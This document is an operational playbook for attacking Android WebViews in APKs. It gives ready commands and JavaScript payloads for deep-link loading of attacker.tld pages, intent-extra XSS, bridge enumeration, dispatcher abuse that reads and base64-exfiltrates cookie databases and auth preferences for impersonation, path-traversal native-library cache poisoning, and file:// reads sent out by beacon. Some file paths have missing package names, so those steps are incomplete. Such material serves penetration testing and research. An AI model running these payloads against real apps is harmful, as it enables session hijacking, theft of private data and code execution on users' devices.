# Android WebView Attack Field Playbook

Operational procedures for assessing WebView attack surface in Android APKs. Every technique assumes you hold the APK, an emulator or device with `adb` access, and the app installed under a debuggable or `run-as`-capable UID.

## Preflight: environment and tooling

**When to use:** Before every WebView assessment — establishes decompilation, routing introspection, and debug attachment.

| Need | Tool / command |
|---|---|
| Decompile | `jadx -d jadx-src app.apk` |
| Manifest (readable) | `apktool d app.apk -o apktool-out` |
| Manifest (introspect) | `apkanalyzer manifest print app.apk` |
| Enumerate exported components | `adb shell dumpsys package com.example.app` |
| Reach internal app data | `adb shell run-as com.example.app ls -R` |
| WebView console | `chrome://inspect` on a host Chrome |
| Runtime instrumentation | Frida / LSPosed on a rooted image |

Install and launch the target before probing:

```
adb install -r app.apk
adb shell am start -n com.example.app/.MainActivity
adb logcat -c
```

Keep a second device with a stock WebView provider so you can compare behaviour across WebView versions.

---

## Technique: WebView configuration triage

**When to use:** First pass on any APK that ships a `WebView`. Establishes the reachable attack surface before dynamic probing.

| Setting | API introduced | Default | Test angle |
|---|---|---|---|
| `setAllowFileAccess()` | 3 (Cupcake 1.5) | `true` (API < 30), `false` (API 30+) | `file://` reachability from page JS |
| `setAllowUniversalAccessFromFileURLs()` | 16 (JB) | `false` when targeting JB+ | cross-origin reads from a `file://` origin |
| `setAllowFileAccessFromFileURLs()` | 16 (JB) | `false` when targeting JB+ | sibling `file://` reads |
| `setJavaScriptEnabled()` | 1 | `false` | prerequisite for every JS-bridge technique |
| `setWebContentsDebuggingEnabled()` | 19 (KitKat) | `false` | console attachment |
| `WebViewAssetLoader` | 21 (Lollipop) | n/a | the safe baseline; absence is a finding |

Decompile and grep for the configuration surface:

```
jadx -d jadx-src app.apk
rg -n 'setAllowFileAccess|setAllowUniversalAccessFromFileURLs|setAllowFileAccessFromFileURLs|setJavaScriptEnabled|setWebContentsDebuggingEnabled|WebViewAssetLoader' jadx-src/
rg -n 'loadUrl\(|loadData\(|loadDataWithBaseURL\(|evaluateJavascript\(' jadx-src/
```

Audit every `WebSettings` mutation site independently — a later call overrides an earlier hardening call, and the effective value is the last write on that instance.

---

## Technique: Deep link → internal WebView sink

**When to use:** The app registers a custom scheme or host and the manifest shows `VIEW` + `BROWSABLE` filters.

1. Dump the manifest and enumerate scheme/host/path filters.

```
apkanalyzer manifest print app.apk | grep -iE 'scheme|host|pathPrefix|pathPattern|BROWSABLE|android.intent.action.VIEW'
```

2. Correlate each filter with the activity that receives it, then find the WebView sink inside that activity.

```
rg -n 'onCreate\(|onNewIntent\(|getIntent\(\)\.getData\(\)|getQueryParameter\("url"\)|loadUrl\(' jadx-src/
```

3. Confirm the activity is exported and reachable by a third-party app.

```
adb shell dumpsys package com.example.app | grep -B5 -A25 'com.example.app/.WebActivity'
```

4. Fire the deep link and confirm the remote page renders inside the app process (check for the app's UI, WebView DevTools target, or the app's cookies in the request to your server).

```
# Template – force load in internal WebView
adb shell am start -a android.intent.action.VIEW \
-d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"

# If a specific Activity must be targeted
adb shell am start -n com.example.app/.WebActivity -a android.intent.action.VIEW \
-d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"
```

5. Prefer the path that renders inside the app over any "open in external browser" path; the in-app path carries the WebView cookie jar and any attached bridge.
6. Probe the injected origin from inside the page (bridge enumeration, cookie read, `file://` fetch) using the payloads in the sections below.

**Impact chain:** remote page executes in the app WebView → app WebView cookies/session exposed → any `@JavascriptInterface` reachable → `content://` or `file://` reachable depending on settings.

---

## Technique: Intent extras → `loadData()` reflected XSS

**When to use:** An exported activity reads a `String` extra and renders it as HTML with `loadData()`.

1. Locate the pattern: `getIntent().getStringExtra(...)` flowing into `loadData`/`loadDataWithBaseURL`.

```
rg -n 'getIntent\(\)\.getStringExtra|getIntent\(\)\.getExtras\(\)\.getString|loadData\(' jadx-src/
```

2. Identify the exporting activity name and the extra key.

```
apkanalyzer manifest print app.apk | grep -B3 -A10 'android:exported="true"'
```

3. Deliver an HTML/JS payload as the extra.

```
# Replace package/component with the vulnerable Activity
adb shell am start -n com.victim/.ExportedWebViewActivity --es data '<script>alert(document.domain)</script>'
```

4. Confirm execution by observing the dialog, the DevTools console, or a callback to your server.

**Note:** the same extra-key trick works against `support_url`-style string extras in intent-scheme handling:

```
adb.exe shell am start -n com.tmh.vulnwebview/.SupportWebView –es support_url "https://example.com/xss.html"
```

5. Escalate inside the page: enumerate bridges, read cookies/localStorage, attempt `file://` and `content://` fetches.

---

## Technique: Order-of-checks bug (JavaScript enabled before allowlist)

**When to use:** The app validates a deep-link URL in stages, and the WebView settings are configured before the final check.

1. Read the sink activity's flow and mark the order of: parse → early validation → `setJavaScriptEnabled(true)` / `configureMixedContent()` → final allowlist → `loadUrl`.

2. Confirm the enabling call is global to the WebView instance, so it survives a late `return`.

3. Fire a deep link whose URL passes the early shape check but fails the final allowlist; if the page still loads with JS active, the ordering bug is confirmed.

```
adb shell am start -a android.intent.action.VIEW \
-d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"
```

4. Verify JS executes by injecting an enumeration probe from the payload page.

```
for (let k in window) {
try { if (typeof window[k] === 'object' || typeof window[k] === 'function') console.log('[JSI]', k); } catch(e){}
}
```

5. Hunt for the same inconsistency elsewhere: compare how each helper normalizes the URL (split/rebuild) against the final comparison; mismatched parsing is the bypass primitive.

```
rg -n 'normalize|canonicalize|Uri\.parse|setJavaScriptEnabled|finalAllowlist|isValidUrl|allowedHosts' jadx-src/
```

---

## Technique: JavaScript bridge enumeration via DevTools

**When to use:** Any app with `addJavascriptInterface` — the bridge is the highest-value native attack surface in the WebView.

1. Enable WebView debugging on the app side if you can patch it (debug builds):

```
WebView.setWebContentsDebuggingEnabled(true);
```

2. If the app is a release build, force it on the device with Frida/LSPosed; for Cordova-based shells:

```
cordova enable webview debugging
```

3. Attach with host Chrome at `chrome://inspect`, select the WebView target, and open the Console.
4. Type the bridge object name to list members, then probe each callable.

```
xbridge
```

5. Test a trivial getter to prove native reachability:

```
alert(javascriptBridge.getSecret())
```

6. Enumerate the exposed surface from inside the page when DevTools is unavailable:

```
for (let k in window) {
try { if (typeof window[k] === 'object' || typeof window[k] === 'function') console.log('[JSI]', k); } catch(e){}
}
```

7. Record every registered object separately. `addJavascriptInterface` calls are independent registrations; a domain check inside one bridge does not restrict another object attached to the same WebView.

```
rg -n 'addJavascriptInterface|@JavascriptInterface' jadx-src/
```

**Precondition note:** reflection-based RCE through the bridge is blocked on modern Android by the `@JavascriptInterface` requirement. Below API 17 (Android 4.2) that requirement is absent, so arbitrary public-method invocation via reflection is in scope — treat API 17+ targets as requiring the annotation, and pre-17 targets as critical.

---

## Technique: Dispatcher-style bridge (`invokeMethod` / `handlerName`)

**When to use:** The app registers one generic entry point that deserializes JSON and dispatches to a named handler.

1. Find the dispatcher and its bridge object name.

```
rg -n 'invokeMethod|handlerName|callbackId|asyncExecute|addJavascriptInterface' jadx-src/
```

2. Enumerate handlers in the decompiled code: look for registration maps, `getModuleName()` implementations, or `when (handlerName)` dispatch tables.

```
rg -n 'getModuleName|when \(handlerName\)|switch \(handler|handlers\[|registerHandler' jadx-src/
```

3. Confirm the request shape from the source, then call the dispatcher from the Console or from an injected payload page. Typical payload:

```
{
"handlerName": "toBase64",
"callbackId": "cb_12345",
"asyncExecute": "true",
"data": { /* handler-specific fields */ }
}
```

4. Watch for the response being posted back into the page via `evaluateJavascript` under `callbackId`; install the callback sink so native can deliver it.

5. Enumerate handler names with targeted probes (`toBase64`, `readFile`, `getClipboard`, `openUrl`, `startActivity`, `getAccountInfo`) and record which accept filesystem, account, or IPC parameters.

**Risk:** any registered handler that performs a privileged action on attacker-supplied `data` is directly callable by setting `handlerName`.

---

## Technique: Arbitrary file read via URI → `File` sink

**When to use:** A bridge handler takes a URI or path, converts it to `new File(...)`, and reads it with no allowlist or sandbox check.

1. Confirm the sink exists in decompiled code.

```
rg -n 'getPath\(\)|new File\(|getUri\(\)|Uri\.parse|readBytes|FileInputStream' jadx-src/
```

2. Note that the read happens in native code, so `setAllowFileAccess(false)` does not mitigate it.
3. Exfiltrate the Chromium WebView cookie database through the `toBase64` handler. The path segments below contain a placeholder for the package name — substitute the real package directory.

```
// Minimal callback sink so native can deliver the response
window.WebViewJavascriptBridge = {
_handleMessageFromObjC: function (data) { console.log(data) }
};

const payload = JSON.stringify({
handlerName: 'toBase64',
callbackId: 'cb_' + Date.now(),
data: { uri: 'file:///data/data/ /app_webview/Default/Cookies' }
});

xbridge.invokeMethod(payload);
```

4. Enumerate alternate cookie DB locations (provider-specific paths, `app_webview_<suffix>` profiles):

```
file:///data/data/ /app_webview/Default/Cookies
file:///data/data/ /app_webview_ /Default/Cookies
```

5. Decode the returned Base64 into a SQLite cookie DB and extract session cookies for impersonation.

```
base64 -d cookies.b64 > Cookies
sqlite3 Cookies "select host_key,name,value,expires_utc from cookies;"
```

6. Also probe `shared_prefs`, `databases/`, `files/`, and the app's own credential stores through the same handler.

---

## Technique: Bridge file write → native-library cache poisoning

**When to use:** A bridge handler accepts Base64/blob content plus a caller-controlled filename, and the app caches native libraries under `code_cache/` and loads them with `System.load()`.

1. Confirm both halves of the chain in the decompiled source.

```
rg -n 'addJavascriptInterface|@JavascriptInterface|System\.load|findLibrary|code_cache|\.exists\(' jadx-src/
```

2. Confirm the write path is not canonicalized: check for `..` rejection, separator rejection, and a canonical-path containment check against the destination directory.
3. Confirm the loader performs no integrity check: look for a hash comparison, signature verification, size check, or trusted manifest before `System.load`.
4. Inspect the existing cache artifacts and their format.

```
adb shell run-as find code_cache -type f -ls
adb exec-out run-as cat code_cache/ > candidate.bin
xxd -l 4 candidate.bin # 504b0304 => ZIP, 7f454c46 => ELF
unzip -l candidate.bin # recover the exact inner path
zipinfo -v candidate.bin # verify STORED/compressed state and offsets
```

5. Reproduce the loader's expected container layout exactly. The inner library must be STORED (not deflated) and page-aligned; 4 KiB alignment is typical, but 16 KiB-aligned devices may require 16 KiB.

```
cache-file.so # ZIP: PK\x03\x04
└── lib/
└── arm64-v8a/
└── libTarget.so # ELF, STORED and page-aligned
```

6. Write the crafted archive through the bridge using the traversal filename, then cold-start the app and observe the loader consuming it.

7. Confirm execution as the app UID (not root) by checking the process identity of the spawned code and the linker log.

```
adb logcat | grep -E 'linker|System\.load|avc:'
```

**Why SELinux rarely blocks this:** AOSP policy permits execute mapping of `app_data_file` for untrusted apps; the separate `execute_no_trans` permission governs executing a file as a new process with a domain transition, not mapping it into the app's own address space.

---

## Technique: `endsWith()` host gate bypass

**When to use:** The app decides whether to open a privileged (JS-enabled, bridge-attached) Activity by matching the URL host with `endsWith`.

1. Locate the gate in the decompiled source.

```
rg -n 'endsWith\(|getHost\(\)|startsWith\(|allowedHost|trusted' jadx-src/
```

2. Model the flawed logic:

```
String host = Uri.parse(url).getHost();
boolean z = true;
if (!host.endsWith(".trusted.com")) {
if (!".trusted.com".endsWith(host)) {
z = false;
}
}
// z==true → open privileged WebView
```

3. Derive the equivalent permissive condition and craft hosts that satisfy the reversed clause (for example `trusted.com` itself, `com`, or a single-label string that the suffix test matches).

```
boolean z = host.endsWith(".trusted.com") ||
".trusted.com".endsWith(host);
```

4. Fire the deep link with the crafted host and confirm the privileged Activity opens with the bridge attached.

5. Report the correct comparison: exact host match, or `host.endsWith("." + trustedHost)` after canonical parsing.

---

## Technique: Custom cookie-store suffix confusion

**When to use:** The app builds its own cookie list or injects cookies into requests instead of relying on the platform cookie policy.

1. Locate the cookie-domain decision logic.

```
rg -n 'endsWith\(|CookieManager|setCookie|setCookieSync|getCookie|domain' jadx-src/
```

2. Confirm the suffix comparison lacks a dot boundary, so `evil-trusted.example` satisfies a check for `trusted.example`.
3. Test the decision end to end: navigate the app's WebView to your controlled server and read the actual `Cookie` header received. A navigation bypass alone does not prove cookie leakage.

```
adb shell am start -a android.intent.action.VIEW \
-d "myscheme://com.example.app/web?url=https://attacker.tld/collect"
```

4. Verify on the server side that the request carried the scoped cookie, and reuse the value to impersonate the user in that origin's session.

---

## Technique: `javascript:` execution primitive via `loadUrl`

**When to use:** The app executes inline JavaScript in a privileged WebView through `loadUrl("javascript:...")` after navigation.

1. Locate the primitive.

```
rg -n 'loadUrl\("javascript:|evaluateJavascript\(' jadx-src/
```

2. Find the code path that triggers it — often a message handler, a JS callback, or a deep-link branch — and reach it after forcing navigation into the privileged WebView.
3. Inject arbitrary JS from the trusted origin. The injected script inherits the WebView's bridge access even if the external page normally would not be permitted.

```
webView.loadUrl("javascript:" + jsPayload);
```

4. Use the primitive to call the dispatcher and reach sensitive handlers:

```
xbridge.invokeMethod(JSON.stringify({handlerName:'toBase64',callbackId:'cb1',data:{uri:'file:///data/data/com.example.app/shared_prefs/auth.xml'}}))
```

---

## Technique: `file://` exfiltration via `XMLHttpRequest`

**When to use:** The WebView has file access enabled (default on API < 30, or explicitly re-enabled) and you have script execution in the page.

1. Confirm the WebView's file-access posture in the decompiled source and by direct test.
2. Read app-private files from the page context. The path below contains a placeholder for the package name.

```
var xhr = new XMLHttpRequest()
if (xhr.readyState == XMLHttpRequest.DONE) {
alert(xhr.responseText)
}
xhr.open(
"GET",
"file:///data/data/com.authenticationfailure.wheresmybrowser/databases/super_secret.db",
true
)
xhr.send(null)
```

3. Extend the read list to `shared_prefs/`, `databases/`, `files/`, and any `no_backup` directory.
4. Exfiltrate to your server by replacing `alert` with a network send, for example an image beacon carrying the payload.

---

## Technique: Second-order WebView XSS via ContentProvider metadata

**When to use:** The app queries an attacker-supplied `content://` URI, stores a display name, and later interpolates it into an HTML sink.

1. Trace the full audit path rather than a single call site: metadata source → persistent state → lifecycle/error path → HTML sink.

```
provider query() -> DISPLAY_NAME -> stored filename
-> resource later becomes unreadable/missing
-> resume/refresh/error handler
-> localized message interpolation
-> innerHTML / outerHTML / insertAdjacentHTML
-> event-handler JavaScript
```

2. Grep hybrid-app sources for the sinks and the delayed triggers together.

```
grep -RniE 'innerHTML|outerHTML|insertAdjacentHTML' assets/www src
grep -RniE 'DISPLAY_NAME|filename|displayName|getLastPathSegment' assets/www src
grep -RniE 'resume|onResume|visibilitychange|refresh|exists|deleted' assets/www src
```

3. Confirm the app stores `OpenableColumns.DISPLAY_NAME` verbatim and later renders it unescaped.
4. Deliver a `content://` URI whose display name carries an event-handler payload; the file bytes are irrelevant.

```
< img src=x onerror='PAYLOAD'>
```

5. Trigger the delayed path — background the app, then resume it, or make the resource disappear so the error handler fires.
6. Confirm execution inside the app's existing WebView document and escalate to bridge enumeration.

---

## Technique: Stateful virtual-file harness

**When to use:** You need to flip a resource between valid and missing on demand to hit the second-order path above.

1. Implement a `ContentProvider` in your own test app that returns attacker-chosen `DISPLAY_NAME` regardless of file bytes.
2. Use `ParcelFileDescriptor.createPipe()` — it yields a read end and a write end, letting the file content be produced entirely in memory.
3. Expose a control flag (a second URI, a query parameter, or a file the provider polls) so you can switch the served resource from valid to missing at will.
4. Drive the target with the URI, flip the flag, then trigger the target's refresh/resume/error path.

---

## Technique: Remote debugging attachment

**When to use:** You need an interactive console for bridge work and cannot patch the app.

1. Determine whether the target WebView is debuggable.
2. Patch a debug build to force it on.

```
if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
WebView.setWebContentsDebuggingEnabled(true);
}
```

3. Or scope it to debuggable builds only:

```
if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
if (0 != (getApplicationInfo().flags & ApplicationInfo.FLAG_DEBUGGABLE))
{ WebView.setWebContentsDebuggingEnabled(true); }
}
```

4. If the build is not debuggable, use Frida/LSPosed to call `WebView.setWebContentsDebuggingEnabled(true)` at runtime, then attach via `chrome://inspect`.
5. Remember what the console gives you: arbitrary JS execution in the WebView context, i.e. everything reachable from a page.

---

## Rapid technique-to-command index

| Technique | Primary command |
|---|---|
| Deep link → WebView | `adb shell am start -a android.intent.action.VIEW -d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"` |
| Intent extra → `loadData` XSS | `adb shell am start -n com.victim/.ExportedWebViewActivity --es data '<script>alert(document.domain)</script>'` |
| Intent scheme extra | `adb.exe shell am start -n com.tmh.vulnwebview/.SupportWebView –es support_url "https://example.com/xss.html"` |
| Bridge surface | `rg -n 'addJavascriptInterface\|@JavascriptInterface' jadx-src/` |
| Dispatcher handlers | `rg -n 'invokeMethod\|handlerName\|callbackId\|getModuleName' jadx-src/` |
| Arbitrary file read | `xbridge.invokeMethod(payload)` with `handlerName: 'toBase64'` and a `file://` URI |
| Cache poisoning triage | `adb exec-out run-as cat code_cache/ > candidate.bin` then `xxd -l 4 candidate.bin` |
| Host gate bypass | `rg -n 'endsWith\(\|getHost\(\)' jadx-src/` |
| Cookie suffix | `rg -n 'endsWith\(\|setCookie\|getCookie' jadx-src/` |
| `javascript:` primitive | `rg -n 'loadUrl\("javascript:\|evaluateJavascript\(' jadx-src/` |
| `file://` read | `xhr.open("GET", "file:///data/data/<pkg>/databases/x.db", true)` |
| Second-order XSS | `grep -RniE 'innerHTML\|outerHTML\|insertAdjacentHTML' assets/www src` |
| Manifest routing | `apkanalyzer manifest print app.apk \| grep -iE 'scheme\|host\|BROWSABLE'` |
